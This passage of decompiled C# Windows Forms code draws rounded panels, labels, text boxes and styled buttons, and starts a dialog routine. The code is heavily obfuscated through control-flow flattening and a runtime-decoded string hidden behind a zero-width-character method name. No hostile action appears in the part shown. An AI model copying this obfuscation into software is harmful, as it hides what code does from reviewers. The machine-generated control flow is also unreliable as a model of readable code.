															goto IL_019d;
														case 0u:
															goto end_IL_017f;
														}
														goto IL_017a;
														IL_019d:
														((IDisposable)solidBrush).Dispose();
														num9 = ((int)num8 * -1596207344) ^ -782692596;
														continue;
														end_IL_017f:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath != null)
										{
											while (true)
											{
												IL_01ba:
												int num10 = 2039966337;
												while (true)
												{
													switch ((num8 = (uint)(num10 ^ 0x2956E9B7)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_01bf;
													case 2u:
														goto IL_01dd;
													case 1u:
														goto end_IL_01bf;
													}
													goto IL_01ba;
													IL_01dd:
													((IDisposable)graphicsPath).Dispose();
													num10 = (int)(num8 * 974248293) ^ -1718979188;
													continue;
													end_IL_01bf:
													break;
												}
												break;
											}
										}
									}
									GraphicsPath graphicsPath2 = _Nd(new Rectangle(rectangle.X, rectangle.Y + 2, rectangle.Width, rectangle.Height), 17);
									try
									{
										SolidBrush solidBrush2 = new SolidBrush(Color.FromArgb(17, _Hj.R, _Hj.G, _Hj.B));
										try
										{
											graphics.FillPath(solidBrush2, graphicsPath2);
										}
										finally
										{
											if (solidBrush2 != null)
											{
												while (true)
												{
													IL_025c:
													int num11 = 1400185757;
													while (true)
													{
														switch ((num8 = (uint)(num11 ^ 0x2956E9B7)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_0261;
														case 2u:
															goto IL_027f;
														case 1u:
															goto end_IL_0261;
														}
														goto IL_025c;
														IL_027f:
														((IDisposable)solidBrush2).Dispose();
														num11 = (int)((num8 * 755153065) ^ 0x12D66C96);
														continue;
														end_IL_0261:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath2 != null)
										{
											while (true)
											{
												IL_029d:
												int num12 = 1883709731;
												while (true)
												{
													switch ((num8 = (uint)(num12 ^ 0x2956E9B7)) % 3)
													{
													case 2u:
														break;
													default:
														goto end_IL_02a2;
													case 1u:
														goto IL_02c0;
													case 0u:
														goto end_IL_02a2;
													}
													goto IL_029d;
													IL_02c0:
													((IDisposable)graphicsPath2).Dispose();
													num12 = (int)(num8 * 59882908) ^ -404874446;
													continue;
													end_IL_02a2:
													break;
												}
												break;
											}
										}
									}
									GraphicsPath graphicsPath3 = _Nd(rectangle, 17);
									try
									{
										SolidBrush solidBrush3 = new SolidBrush(_Aj);
										try
										{
											graphics.FillPath(solidBrush3, graphicsPath3);
										}
										finally
										{
											if (solidBrush3 != null)
											{
												while (true)
												{
													IL_02fe:
													int num13 = 794826788;
													while (true)
													{
														switch ((num8 = (uint)(num13 ^ 0x2956E9B7)) % 3)
														{
														case 2u:
															break;
														default:
															goto end_IL_0303;
														case 1u:
															goto IL_0321;
														case 0u:
															goto end_IL_0303;
														}
														goto IL_02fe;
														IL_0321:
														((IDisposable)solidBrush3).Dispose();
														num13 = (int)(num8 * 1932079294) ^ -549231965;
														continue;
														end_IL_0303:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath3 != null)
										{
											while (true)
											{
												IL_033f:
												int num14 = 2040009595;
												while (true)
												{
													switch ((num8 = (uint)(num14 ^ 0x2956E9B7)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_0344;
													case 2u:
														goto IL_0362;
													case 1u:
														goto end_IL_0344;
													}
													goto IL_033f;
													IL_0362:
													((IDisposable)graphicsPath3).Dispose();
													num14 = (int)((num8 * 1133891910) ^ 0x2435D84C);
													continue;
													end_IL_0344:
													break;
												}
												break;
											}
										}
									}
									GraphicsPath graphicsPath4 = _Nd(rectangle, 17);
									try
									{
										Pen pen = new Pen(_Ek, 1f);
										try
										{
											graphics.DrawPath(pen, graphicsPath4);
										}
										finally
										{
											if (pen != null)
											{
												while (true)
												{
													IL_03a5:
													int num15 = 486601444;
													while (true)
													{
														switch ((num8 = (uint)(num15 ^ 0x2956E9B7)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_03aa;
														case 2u:
															goto IL_03c8;
														case 1u:
															goto end_IL_03aa;
														}
														goto IL_03a5;
														IL_03c8:
														((IDisposable)pen).Dispose();
														num15 = (int)(num8 * 1658189794) ^ -176139243;
														continue;
														end_IL_03aa:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath4 != null)
										{
											while (true)
											{
												IL_03e6:
												int num16 = 508549578;
												while (true)
												{
													switch ((num8 = (uint)(num16 ^ 0x2956E9B7)) % 3)
													{
													case 2u:
														break;
													default:
														goto end_IL_03eb;
													case 1u:
														goto IL_0409;
													case 0u:
														goto end_IL_03eb;
													}
													goto IL_03e6;
													IL_0409:
													((IDisposable)graphicsPath4).Dispose();
													num16 = (int)(num8 * 157121110) ^ -494136657;
													continue;
													end_IL_03eb:
													break;
												}
												break;
											}
										}
									}
									goto end_IL_005a;
									IL_0086:
									if (!current.Visible)
									{
										goto end_IL_005a;
									}
									num7 = ((int)num8 * -917369580) ^ -1152698386;
									continue;
									IL_00a1:
									if (rectangle.Right < 0)
									{
										goto end_IL_005a;
									}
									num7 = ((int)num8 * -1583881342) ^ 0x45D6DF0F;
									continue;
									IL_0069:
									if (rectangle.Bottom < 0)
									{
										goto end_IL_005a;
									}
									num7 = (int)((num8 * 1921902056) ^ 0x2B1810A9);
									continue;
									IL_00c1:
									if (current == null)
									{
										goto end_IL_005a;
									}
									num7 = (int)((num8 * 1284343877) ^ 0x2C62355);
								}
								continue;
								end_IL_005a:
								break;
							}
						}
					};
					num = -2036433835;
					continue;
				case 1u:
					return;
				}
				break;
			}
		}
	}

	public static Panel _nI(Point P_0, Size P_1)
	{
		Panel _qA = default;
		while (true)
		{
			int num = 171515617;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x4FF6DE14)) % 4)
				{
				case 3u:
					break;
				case 1u:
					_qA = _xg(P_0, P_1, false);
					_qA.BackColor = _jI;
					num = (int)((num2 * 1938495685) ^ 0x7C2E42DB);
					continue;
				case 2u:
					_qA.Paint += (object obj, PaintEventArgs e) =>
					{
						Graphics graphics = e.Graphics;
						int width = default;
						while (true)
						{
							int num3 = 237533234;
							while (true)
							{
								uint num4;
								switch ((num4 = (uint)(num3 ^ 0x2D7E8FC1)) % 4)
								{
								case 0u:
									break;
								case 3u:
									graphics.SmoothingMode = SmoothingMode.AntiAlias;
									num3 = (int)(num4 * 565940518) ^ -1236043079;
									continue;
								case 2u:
									width = _qA.Width;
									num3 = (int)(num4 * 498507611) ^ -1099324318;
									continue;
								default:
								{
									int height = _qA.Height;
									GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, width - 1, height - 1), 10);
									try
									{
										Pen pen = new Pen(_bC, 1f);
										try
										{
											graphics.DrawLine(pen, 12, height - 2, width - 13, height - 2);
										}
										finally
										{
											if (pen != null)
											{
												while (true)
												{
													IL_00ad:
													int num5 = 1516587676;
													while (true)
													{
														switch ((num4 = (uint)(num5 ^ 0x2D7E8FC1)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_00b2;
														case 1u:
															goto IL_00d0;
														case 2u:
															goto end_IL_00b2;
														}
														goto IL_00ad;
														IL_00d0:
														((IDisposable)pen).Dispose();
														num5 = (int)((num4 * 1759063275) ^ 0xDA1BC1D);
														continue;
														end_IL_00b2:
														break;
													}
													break;
												}
											}
										}
										Pen pen2 = new Pen(_qi, 1f);
										try
										{
											graphics.DrawLine(pen2, 12, 1, width - 13, 1);
										}
										finally
										{
											if (pen2 != null)
											{
												while (true)
												{
													IL_010f:
													int num6 = 1369205011;
													while (true)
													{
														switch ((num4 = (uint)(num6 ^ 0x2D7E8FC1)) % 3)
														{
														case 0u:
															break;
														default:
															goto end_IL_0114;
														case 1u:
															goto IL_0132;
														case 2u:
															goto end_IL_0114;
														}
														goto IL_010f;
														IL_0132:
														((IDisposable)pen2).Dispose();
														num6 = (int)((num4 * 787272113) ^ 0x706F7ED2);
														continue;
														end_IL_0114:
														break;
													}
													break;
												}
											}
										}
										Pen pen3 = new Pen(_Ek, 1f);
										try
										{
											graphics.DrawPath(pen3, graphicsPath);
											return;
										}
										finally
										{
											if (pen3 != null)
											{
												while (true)
												{
													IL_016a:
													int num7 = 1921193353;
													while (true)
													{
														switch ((num4 = (uint)(num7 ^ 0x2D7E8FC1)) % 3)
														{
														case 2u:
															break;
														default:
															goto end_IL_016f;
														case 1u:
															goto IL_018d;
														case 0u:
															goto end_IL_016f;
														}
														goto IL_016a;
														IL_018d:
														((IDisposable)pen3).Dispose();
														num7 = ((int)num4 * -1360361692) ^ 0x74650C88;
														continue;
														end_IL_016f:
														break;
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (graphicsPath != null)
										{
											while (true)
											{
												IL_01aa:
												int num8 = 746703498;
												while (true)
												{
													switch ((num4 = (uint)(num8 ^ 0x2D7E8FC1)) % 3)
													{
													case 2u:
														break;
													default:
														goto end_IL_01af;
													case 1u:
														goto IL_01cd;
													case 0u:
														goto end_IL_01af;
													}
													goto IL_01aa;
													IL_01cd:
													((IDisposable)graphicsPath).Dispose();
													num8 = (int)(num4 * 1683865466) ^ -1508331879;
													continue;
													end_IL_01af:
													break;
												}
												break;
											}
										}
									}
								}
								}
								break;
							}
						}
					};
					num = (int)((num2 * 1482846288) ^ 0x260A7E84);
					continue;
				default:
					return _qA;
				}
				break;
			}
		}
	}

	public static Panel _Ed(int P_0, int P_1, int P_2)
	{
		Panel panel = new Panel();
		panel.Location = new Point(P_0, P_1);
		while (true)
		{
			int num = -130543494;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -2008060723)) % 3)
				{
				case 2u:
					break;
				case 1u:
					goto IL_0035;
				default:
					panel.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
					return panel;
				}
				break;
				IL_0035:
				panel.Size = new Size(P_2, 1);
				panel.BackColor = _ae;
				num = ((int)num2 * -1469229744) ^ -399515429;
			}
		}
	}

	public static void _bH(Panel P_0, string P_1, int P_2, int P_3)
	{
		_rl(P_0, P_1, P_2, P_3, 0);
	}

	public static void _rl(Panel P_0, string P_1, int P_2, int P_3, int P_4)
	{
		Panel panel = new Panel();
		Label label = default;
		Panel panel2 = default;
		while (true)
		{
			int num = 1681550936;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x45C87696)) % 9)
				{
				case 6u:
					break;
				case 4u:
					panel.Location = new Point(P_2, P_3 + 2);
					num = ((int)num2 * -2028907707) ^ -1541284609;
					continue;
				case 2u:
					panel.Region = new Region(_Nd(new Rectangle(0, 0, 4, 16), 2));
					num = ((int)num2 * -1522879396) ^ -1609400860;
					continue;
				case 3u:
					label = new Label();
					label.Text = P_1;
					num = (int)((num2 * 207289661) ^ 0x56FB53BA);
					continue;
				case 1u:
					P_0.Controls.Add(panel);
					num = ((int)num2 * -1857871057) ^ 0x73AC72CE;
					continue;
				case 7u:
					label.ForeColor = _7d;
					num = ((int)num2 * -1586807052) ^ 0x6C09776C;
					continue;
				case 8u:
					panel.Size = new Size(4, 16);
					panel.BackColor = _oi;
					num = ((int)num2 * -727855537) ^ -960926552;
					continue;
				case 0u:
					label.Font = _AC;
					num = (int)((num2 * 477587882) ^ 0x44A8CAA2);
					continue;
				default:
					label.AutoSize = true;
					label.BackColor = Color.Transparent;
					label.Location = new Point(P_2 + 13, P_3);
					P_0.Controls.Add(label);
					try
					{
						int width = TextRenderer.MeasureText(P_1, _AC).Width;
						int num3 = P_2 + 13 + width + 12;
						int num4 = P_0.Width - num3 - 18 - P_4;
						while (true)
						{
							int num5 = 1782032377;
							while (true)
							{
								switch ((num2 = (uint)(num5 ^ 0x45C87696)) % 6)
								{
								case 3u:
									break;
								default:
									return;
								case 2u:
									P_0.Controls.Add(panel2);
									num5 = ((int)num2 * -872451182) ^ -580120856;
									continue;
								case 4u:
									panel2 = new Panel();
									panel2.Location = new Point(num3, P_3 + 11);
									panel2.Size = new Size(num4, 1);
									panel2.BackColor = Color.FromArgb(26, 62, 55, 45);
									num5 = (int)(num2 * 738436978) ^ -1592135713;
									continue;
								case 1u:
								{
									int num6;
									int num7;
									if (num4 <= 40)
									{
										num6 = 1147452767;
										num7 = num6;
									}
									else
									{
										num6 = 1256388487;
										num7 = num6;
									}
									num5 = num6 ^ (int)(num2 * 774158037);
									continue;
								}
								case 5u:
									panel2.Anchor = AnchorStyles.Top | AnchorStyles.Left | AnchorStyles.Right;
									num5 = ((int)num2 * -1373654345) ^ -727080117;
									continue;
								case 0u:
									return;
								}
								break;
							}
						}
					}
					catch
					{
						return;
					}
				}
				break;
			}
		}
	}

	public static Label _RK(string P_0, int P_1, int P_2, int P_3, int P_4, Color P_5, ContentAlignment P_6)
	{
		Label label = new Label();
		while (true)
		{
			int num = 754362535;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x31F54AA2)) % 9)
				{
				case 2u:
					break;
				case 1u:
					label.Font = _3E;
					num = (int)((num2 * 1223431395) ^ 0x51F49D13);
					continue;
				case 3u:
					label.BackColor = Color.Transparent;
					num = ((int)num2 * -105982767) ^ 0x7280B5B9;
					continue;
				case 6u:
					label.TextAlign = P_6;
					num = ((int)num2 * -725688459) ^ -1597635796;
					continue;
				case 5u:
					label.Text = P_0;
					num = (int)((num2 * 2030138319) ^ 0x16E242A);
					continue;
				case 0u:
					label.Location = new Point(P_1, P_2);
					num = (int)(num2 * 1095637531) ^ -1030775175;
					continue;
				case 7u:
					label.Size = new Size(P_3, P_4);
					num = (int)(num2 * 1175967925) ^ -1247906437;
					continue;
				case 4u:
					label.ForeColor = P_5;
					num = ((int)num2 * -1983853932) ^ -962380276;
					continue;
				default:
					return label;
				}
				break;
			}
		}
	}

	public static TextBox _aJ(Point P_0, Size P_1)
	{
		TextBox textBox = new TextBox();
		while (true)
		{
			int num = -2067676117;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -1609144380)) % 9)
				{
				case 4u:
					break;
				case 2u:
					textBox.Location = P_0;
					num = ((int)num2 * -9838932) ^ -270044065;
					continue;
				case 8u:
					textBox.ScrollBars = ScrollBars.None;
					num = (int)(num2 * 2050038857) ^ -1179113171;
					continue;
				case 0u:
					textBox.Multiline = true;
					num = (int)((num2 * 546570877) ^ 0x6238A2AE);
					continue;
				case 1u:
					textBox.BackColor = _FM;
					num = ((int)num2 * -2051769244) ^ 0x50B73733;
					continue;
				case 5u:
					textBox.WordWrap = false;
					num = ((int)num2 * -832557486) ^ -281945336;
					continue;
				case 7u:
					textBox.ForeColor = _7d;
					textBox.Font = _Wj;
					num = (int)(num2 * 1291775270) ^ -2030650359;
					continue;
				case 3u:
					textBox.Size = P_1;
					textBox.BorderStyle = BorderStyle.FixedSingle;
					num = (int)((num2 * 1060323094) ^ 0xBAA3857);
					continue;
				default:
					return textBox;
				}
				break;
			}
		}
	}

	public static void _Zm(Button P_0, int P_1)
	{
		try
		{
			if (P_0 == null)
			{
				while (true)
				{
					uint num;
					switch ((num = 117356551u) % 3)
					{
					case 2u:
						continue;
					case 1u:
						return;
					}
					break;
				}
			}
			_9B(P_0, P_1);
			P_0.Invalidate();
		}
		catch
		{
		}
	}

	public static Button _1f(string P_0, int P_1, int P_2, int P_3, int P_4, int P_5)
	{
		Button _mC = new Button();
		while (true)
		{
			int num = 1031811809;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x4B65682A)) % 6)
				{
				case 4u:
					break;
				case 1u:
					_mC.Text = P_0;
					_mC.Location = new Point(P_1, P_2);
					_mC.Size = new Size(P_3, P_4);
					_mC.FlatStyle = FlatStyle.Flat;
					_mC.Font = _Wj;
					num = (int)((num2 * 1845213785) ^ 0x4D0B5D83);
					continue;
				case 5u:
					_mC.Region = new Region(_Nd(new Rectangle(0, 0, P_3, P_4), 8));
					_9B(_mC, P_5);
					num = (int)(num2 * 1452610975) ^ -1522937617;
					continue;
				case 0u:
					_mC.Cursor = Cursors.Hand;
					_mC.TabStop = true;
					num = ((int)num2 * -4235865) ^ 0x6838AA71;
					continue;
				case 3u:
					_mC.UseVisualStyleBackColor = false;
					num = (int)(num2 * 318462117) ^ -2071272156;
					continue;
				default:
					_mC.Paint += (object obj, PaintEventArgs e) =>
					{
						if (!_mC.Enabled)
						{
							goto IL_000d;
						}
						goto IL_0045;
						IL_000d:
						int num3 = 1608290692;
						goto IL_0012;
						IL_0012:
						int width = default;
						Graphics graphics = default;
						uint num4;
						switch ((num4 = (uint)(num3 ^ 0x56573055)) % 4)
						{
						case 2u:
							break;
						case 1u:
							return;
						case 0u:
							goto IL_0045;
						default:
						{
							int height = _mC.Height;
							GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, width - 1, height - 1), 8);
							try
							{
								Color backColor = _mC.BackColor;
								float num5 = ((float)(int)backColor.R * 0.299f + (float)(int)backColor.G * 0.587f + (float)(int)backColor.B * 0.114f) / 255f;
								Color color = default;
								Color color2 = default;
								Color color3 = default;
								while (true)
								{
									int num6 = 849863745;
									while (true)
									{
										switch ((num4 = (uint)(num6 ^ 0x56573055)) % 7)
										{
										case 3u:
											break;
										case 6u:
										{
											int num11;
											int num12;
											if (num5 >= 0.55f)
											{
												num11 = 716052430;
												num12 = num11;
											}
											else
											{
												num11 = 723483221;
												num12 = num11;
											}
											num6 = num11 ^ (int)(num4 * 1762770060);
											continue;
										}
										case 0u:
											color = _LH;
											color2 = _2e;
											num6 = 806160549;
											continue;
										case 5u:
											num6 = (int)((num4 * 268674046) ^ 0x47C20081);
											continue;
										case 1u:
											color = ControlPaint.Light(backColor, 0.3f);
											color2 = ControlPaint.Dark(backColor, 0.3f);
											color3 = Color.FromArgb(64, 0, 0, 0);
											num6 = ((int)num4 * -894432991) ^ -2123647914;
											continue;
										case 4u:
											color3 = _UB;
											num6 = ((int)num4 * -2027821921) ^ -1408119925;
											continue;
										default:
										{
											Pen pen = new Pen(color, 1f);
											try
											{
												graphics.DrawLine(pen, 9, 1, width - 10, 1);
											}
											finally
											{
												if (pen != null)
												{
													while (true)
													{
														IL_01be:
														int num7 = 728468174;
														while (true)
														{
															switch ((num4 = (uint)(num7 ^ 0x56573055)) % 3)
															{
															case 2u:
																break;
															default:
																goto end_IL_01c3;
															case 1u:
																goto IL_01e1;
															case 0u:
																goto end_IL_01c3;
															}
															goto IL_01be;
															IL_01e1:
															((IDisposable)pen).Dispose();
															num7 = ((int)num4 * -962660020) ^ 0x9CDAC15;
															continue;
															end_IL_01c3:
															break;
														}
														break;
													}
												}
											}
											Pen pen2 = new Pen(color2, 1f);
											try
											{
												graphics.DrawLine(pen2, 9, height - 1, width - 10, height - 1);
											}
											finally
											{
												if (pen2 != null)
												{
													while (true)
													{
														IL_0221:
														int num8 = 630005418;
														while (true)
														{
															switch ((num4 = (uint)(num8 ^ 0x56573055)) % 3)
															{
															case 2u:
																break;
															default:
																goto end_IL_0226;
															case 1u:
																goto IL_0244;
															case 0u:
																goto end_IL_0226;
															}
															goto IL_0221;
															IL_0244:
															((IDisposable)pen2).Dispose();
															num8 = (int)(num4 * 136281197) ^ -1094080305;
															continue;
															end_IL_0226:
															break;
														}
														break;
													}
												}
											}
											Pen pen3 = new Pen(Color.FromArgb(12, 0, 0, 0), 1f);
											try
											{
												graphics.DrawLine(pen3, 10, height - 2, width - 11, height - 2);
											}
											finally
											{
												if (pen3 != null)
												{
													while (true)
													{
														IL_028c:
														int num9 = 747596949;
														while (true)
														{
															switch ((num4 = (uint)(num9 ^ 0x56573055)) % 3)
															{
															case 2u:
																break;
															default:
																goto end_IL_0291;
															case 1u:
																goto IL_02af;
															case 0u:
																goto end_IL_0291;
															}
															goto IL_028c;
															IL_02af:
															((IDisposable)pen3).Dispose();
															num9 = (int)(num4 * 1098515538) ^ -1778624099;
															continue;
															end_IL_0291:
															break;
														}
														break;
													}
												}
											}
											Pen pen4 = new Pen(color3, 1f);
											try
											{
												graphics.DrawPath(pen4, graphicsPath);
												return;
											}
											finally
											{
												if (pen4 != null)
												{
													while (true)
													{
														IL_02e4:
														int num10 = 816545790;
														while (true)
														{
															switch ((num4 = (uint)(num10 ^ 0x56573055)) % 3)
															{
															case 2u:
																break;
															default:
																goto end_IL_02e9;
															case 1u:
																goto IL_0307;
															case 0u:
																goto end_IL_02e9;
															}
															goto IL_02e4;
															IL_0307:
															((IDisposable)pen4).Dispose();
															num10 = ((int)num4 * -1831169503) ^ -203010621;
															continue;
															end_IL_02e9:
															break;
														}
														break;
													}
												}
											}
										}
										}
										break;
									}
								}
							}
							finally
							{
								if (graphicsPath != null)
								{
									while (true)
									{
										IL_0324:
										int num13 = 1916967444;
										while (true)
										{
											switch ((num4 = (uint)(num13 ^ 0x56573055)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_0329;
											case 1u:
												goto IL_0347;
											case 2u:
												goto end_IL_0329;
											}
											goto IL_0324;
											IL_0347:
											((IDisposable)graphicsPath).Dispose();
											num13 = ((int)num4 * -1649403276) ^ 0x35FF70A7;
											continue;
											end_IL_0329:
											break;
										}
										break;
									}
								}
							}
						}
						}
						goto IL_000d;
						IL_0045:
						graphics = e.Graphics;
						graphics.SmoothingMode = SmoothingMode.AntiAlias;
						width = _mC.Width;
						num3 = 1962889514;
						goto IL_0012;
					};
					return _mC;
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static void _9B(Button P_0, int P_1)
	{
		if (P_0 == null)
		{
			goto IL_0006;
		}
		goto IL_024f;
		IL_0006:
		int num = 1925678228;
		goto IL_000b;
		IL_000b:
		Color mouseDownBackColor = default;
		Color foreColor = default;
		Color backColor = default;
		Color mouseOverBackColor = default;
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ 0x16C2BDA5)) % 37)
			{
			case 3u:
				break;
			default:
				return;
			case 25u:
				goto IL_00b5;
			case 26u:
				mouseDownBackColor = _jD;
				foreColor = _Pg;
				num = (int)(num2 * 978157381) ^ -1878718850;
				continue;
			case 31u:
				mouseDownBackColor = _YE;
				foreColor = _qb;
				num = ((int)num2 * -162771819) ^ -711472576;
				continue;
			case 32u:
				goto IL_010b;
			case 28u:
				backColor = _oi;
				num = (int)((num2 * 689350284) ^ 0x2387D10E);
				continue;
			case 13u:
				backColor = _Ie;
				num = ((int)num2 * -1998619340) ^ -25648584;
				continue;
			case 18u:
				P_0.FlatAppearance.BorderSize = 0;
				P_0.UseVisualStyleBackColor = false;
				P_0.BackColor = backColor;
				num = ((int)num2 * -1268415572) ^ -2005370606;
				continue;
			case 27u:
				foreColor = _Bi;
				num = (int)((num2 * 548699219) ^ 0x559A20B5);
				continue;
			case 8u:
				backColor = _ZK;
				num = 1193944311;
				continue;
			case 21u:
				goto IL_01ab;
			case 23u:
				mouseOverBackColor = _Ud;
				num = (int)((num2 * 381803202) ^ 0x6A1B42C0);
				continue;
			case 20u:
				backColor = _Di;
				mouseOverBackColor = ControlPaint.Light(_Di, 0.12f);
				num = (int)((num2 * 1336127925) ^ 0x4E151CFF);
				continue;
			case 12u:
				mouseDownBackColor = _2G;
				num = ((int)num2 * -2102648528) ^ -1726113132;
				continue;
			case 30u:
				foreColor = _7d;
				num = ((int)num2 * -391128381) ^ -699948087;
				continue;
			case 6u:
				goto IL_0237;
			case 17u:
				goto IL_024f;
			case 16u:
				mouseOverBackColor = _9c;
				num = ((int)num2 * -1730400844) ^ 0x584A575A;
				continue;
			case 14u:
				foreColor = _qL;
				num = ((int)num2 * -1978317592) ^ -251728905;
				continue;
			case 7u:
				mouseDownBackColor = _Kf;
				num = ((int)num2 * -2130288698) ^ -841627431;
				continue;
			case 35u:
				return;
			case 0u:
				P_0.FlatAppearance.MouseOverBackColor = mouseOverBackColor;
				num = ((int)num2 * -1814994492) ^ 0x4AB62D9A;
				continue;
			case 15u:
				num = ((int)num2 * -1865924378) ^ -830859935;
				continue;
			case 9u:
				P_0.ForeColor = foreColor;
				num = (int)((num2 * 18489436) ^ 0x1831656);
				continue;
			case 29u:
				mouseOverBackColor = _IB;
				mouseDownBackColor = _3d;
				num = ((int)num2 * -103916066) ^ -695242341;
				continue;
			case 34u:
				P_0.FlatAppearance.MouseDownBackColor = mouseDownBackColor;
				num = ((int)num2 * -1248139327) ^ 0x7C5436E6;
				continue;
			case 36u:
				num = ((int)num2 * -1793966894) ^ 0x69B3F8A9;
				continue;
			case 2u:
				backColor = _3c;
				num = (int)(num2 * 212323349) ^ -1091541272;
				continue;
			case 22u:
				num = (int)((num2 * 663502747) ^ 0x6BE22590);
				continue;
			case 33u:
				mouseDownBackColor = ControlPaint.Dark(_Di, 0.06f);
				foreColor = ColorTranslator.FromHtml(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(445778001));
				num = 1120774130;
				continue;
			case 11u:
				P_0.FlatStyle = FlatStyle.Flat;
				num = 1324255891;
				continue;
			case 10u:
			{
				int num3;
				int num4;
				if (P_1 != 0)
				{
					num3 = 1849393779;
					num4 = num3;
				}
				else
				{
					num3 = 1820176361;
					num4 = num3;
				}
				num = num3 ^ ((int)num2 * -1140159357);
				continue;
			}
			case 24u:
				backColor = _5G;
				num = ((int)num2 * -391482176) ^ -328634899;
				continue;
			case 4u:
				mouseOverBackColor = _Wh;
				num = (int)((num2 * 929560734) ^ 0x46C07B98);
				continue;
			case 5u:
				mouseOverBackColor = _sc;
				num = ((int)num2 * -1495207866) ^ -2081009527;
				continue;
			case 19u:
				P_0.Invalidate();
				num = (int)((num2 * 1551894631) ^ 0x3FC5E1F0);
				continue;
			case 1u:
				return;
			}
			break;
			IL_0237:
			int num5;
			if (P_1 != 3)
			{
				num = 42553171;
				num5 = num;
			}
			else
			{
				num = 16762314;
				num5 = num;
			}
			continue;
			IL_010b:
			int num6;
			if (P_1 != 5)
			{
				num = 172340262;
				num6 = num;
			}
			else
			{
				num = 377684344;
				num6 = num;
			}
			continue;
			IL_00b5:
			int num7;
			if (P_1 != 4)
			{
				num = 156249827;
				num7 = num;
			}
			else
			{
				num = 1012801885;
				num7 = num;
			}
			continue;
			IL_01ab:
			int num8;
			if (P_1 != 1)
			{
				num = 633718778;
				num8 = num;
			}
			else
			{
				num = 849712973;
				num8 = num;
			}
		}
		goto IL_0006;
		IL_024f:
		P_0.Tag = P_1;
		num = 1746367499;
		goto IL_000b;
	}

	public static void _XL(Button P_0, bool P_1)
	{
		if (P_0 == null)
		{
			goto IL_0003;
		}
		goto IL_0060;
		IL_0003:
		int num = -1591053323;
		goto IL_0008;
		IL_0008:
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ -1150373198)) % 8)
			{
			case 6u:
				break;
			case 1u:
				P_0.Invalidate();
				return;
			case 0u:
				P_0.Enabled = true;
				num = -2059846194;
				continue;
			case 2u:
				goto IL_0060;
			case 7u:
				return;
			case 3u:
				P_0.FlatAppearance.MouseOverBackColor = _hd;
				P_0.FlatAppearance.MouseDownBackColor = _hd;
				num = ((int)num2 * -505330892) ^ 0x3848215F;
				continue;
			case 5u:
				P_0.Enabled = false;
				P_0.FlatAppearance.BorderSize = 0;
				P_0.BackColor = _hd;
				P_0.ForeColor = _yf;
				num = ((int)num2 * -28262583) ^ 0x3EAD3E3C;
				continue;
			default:
				_9B(P_0, (P_0.Tag is int) ? ((int)P_0.Tag) : 2);
				return;
			}
			break;
		}
		goto IL_0003;
		IL_0060:
		int num3;
		if (!P_1)
		{
			num = -1018643758;
			num3 = num;
		}
		else
		{
			num = -43380369;
			num3 = num;
		}
		goto IL_0008;
	}

	public static bool _LB(string P_0)
	{
		ThreadStart threadStart = null;
		_TJ tJ = default;
		Thread thread = default;
		while (true)
		{
			int num = 210236489;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x610CD230)) % 4)
				{
				case 3u:
					break;
				case 1u:
					tJ = new _TJ();
					num = (int)((num2 * 777848045) ^ 0x1838AA2F);
					continue;
				case 2u:
					tJ._1C = P_0;
					num = (int)((num2 * 950450599) ^ 0x20DF756E);
					continue;
				default:
					tJ._uC = false;
					try
					{
						if (threadStart == null)
						{
							goto IL_0063;
						}
						goto IL_00e8;
						IL_0063:
						int num3 = 747852834;
						goto IL_0068;
						IL_0068:
						while (true)
						{
							switch ((num2 = (uint)(num3 ^ 0x610CD230)) % 6)
							{
							case 2u:
								break;
							default:
								goto end_IL_005d;
							case 1u:
								thread.SetApartmentState(ApartmentState.STA);
								thread.Start();
								num3 = ((int)num2 * -1338679491) ^ 0x1047416E;
								continue;
							case 3u:
								thread.Join(4000);
								num3 = (int)(num2 * 1236185904) ^ -912463972;
								continue;
							case 4u:
								threadStart = tJ._CG;
								num3 = ((int)num2 * -344718799) ^ 0x48F712F;
								continue;
							case 5u:
								goto IL_00e8;
							case 0u:
								goto end_IL_005d;
							}
							break;
						}
						goto IL_0063;
						IL_00e8:
						thread = new Thread(threadStart);
						thread.IsBackground = true;
						num3 = 844604093;
						goto IL_0068;
						end_IL_005d:;
					}
					catch
					{
					}
					return tJ._uC;
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static DialogResult _dK(IWin32Window P_0, int P_1, string P_2, string P_3, string P_4, string P_5, string P_6, string P_7 = null)
	{
		int _Fh = default;
		DialogResult result = default;
		Color _qh = default;
		int x = default;
		int num9 = default;
		int num15 = default;
		Label label = default;
		int num10 = default;
		string[] array = default;
		Label label2 = default;
		Size size = default;
		Form _cI = default;
		Label label3 = default;
		Button button = default;
		int num16 = default;
		int num17 = default;
		int num20 = default;
		int num5 = default;
		int num6 = default;
		Panel panel3 = default;
		Font font3 = default;
		Font font = default;
		Font font2 = default;
